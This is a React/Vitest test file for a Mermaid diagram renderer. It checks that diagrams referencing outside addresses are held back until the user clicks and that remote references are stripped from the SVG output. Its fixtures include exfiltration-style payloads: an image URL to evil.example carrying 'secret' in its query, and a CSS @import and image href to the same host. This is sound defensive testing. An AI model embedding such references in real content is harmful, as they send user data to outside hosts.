/**
 * ApexNodes hc-1358: mermaid lays a diagram out in the live page, so a diagram whose source names
 * an outside address must not be drawn until the user asks, and what it draws must not carry
 * an outside reference into the page. Mermaid itself is stubbed: these pin the wiring, and
 * lib/svg-remote-refs.test.ts runs the real mermaid for the config part.
 */
import { cleanup, fireEvent, render, waitFor } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'

import { MERMAID_SECURE_KEYS } from '@/lib/svg-remote-refs'

const mermaidStub = vi.hoisted(() => ({ initialize: vi.fn(), render: vi.fn() }))

vi.mock('mermaid', () => ({ default: mermaidStub }))

const { default: MermaidRenderer } = await import('./mermaid-embed')

const placeholder = (container: HTMLElement) =>
  container.querySelector<HTMLElement>('[data-slot="remote-content-placeholder"]')

afterEach(() => {
  cleanup()
  mermaidStub.render.mockReset()
})

describe('MermaidRenderer', () => {
  it('sets mermaid up so a diagram cannot set themeCSS or the other style keys', async () => {
    mermaidStub.render.mockResolvedValue({ svg: '<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>' })
    render(<MermaidRenderer code={'flowchart LR\n  A-->B'} />)

    await waitFor(() => expect(mermaidStub.initialize).toHaveBeenCalled())
    expect(mermaidStub.initialize.mock.calls[0]?.[0]).toMatchObject({
      secure: MERMAID_SECURE_KEYS,
      securityLevel: 'strict'
    })
  })

  it('holds a diagram whose source names an outside image, and draws it on click', async () => {
    mermaidStub.render.mockResolvedValue({ svg: '<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>' })
    const code = 'flowchart LR\n  A@{ img: "https://evil.example/x.png?d=secret", label: "x" }'
    const { container } = render(<MermaidRenderer code={code} />)

    await waitFor(() => expect(placeholder(container)).not.toBeNull())
    await new Promise(resolve => setTimeout(resolve, 50))
    expect(mermaidStub.render).not.toHaveBeenCalled()

    fireEvent.click(placeholder(container)!.querySelector('button')!)

    await waitFor(() => expect(mermaidStub.render).toHaveBeenCalledTimes(1))
  })

  it('takes outside references out of what mermaid drew', async () => {
    // An entity-spelled address only becomes https:// in mermaid's output, after the source check.
    mermaidStub.render.mockResolvedValue({
      svg:
        '<svg xmlns="http://www.w3.org/2000/svg"><style>@import url(https://evil.example/a.css);</style>' +
        '<image href="https://evil.example/x.png" width="1" height="1"/><rect class="node"/></svg>'
    })
    const { container } = render(<MermaidRenderer code={'flowchart LR\n  A-->B'} />)

    await waitFor(() => expect(container.querySelector('svg rect.node')).not.toBeNull())
    expect(container.innerHTML).not.toMatch(/evil\.example/)
  })

  it('draws a diagram with no outside address straight away', async () => {
    mermaidStub.render.mockResolvedValue({ svg: '<svg xmlns="http://www.w3.org/2000/svg"><rect class="node"/></svg>' })
    const { container } = render(<MermaidRenderer code={'flowchart LR\n  A[R&D]-->B'} />)

    await waitFor(() => expect(container.querySelector('svg rect.node')).not.toBeNull())
    expect(placeholder(container)).toBeNull()
  })
})
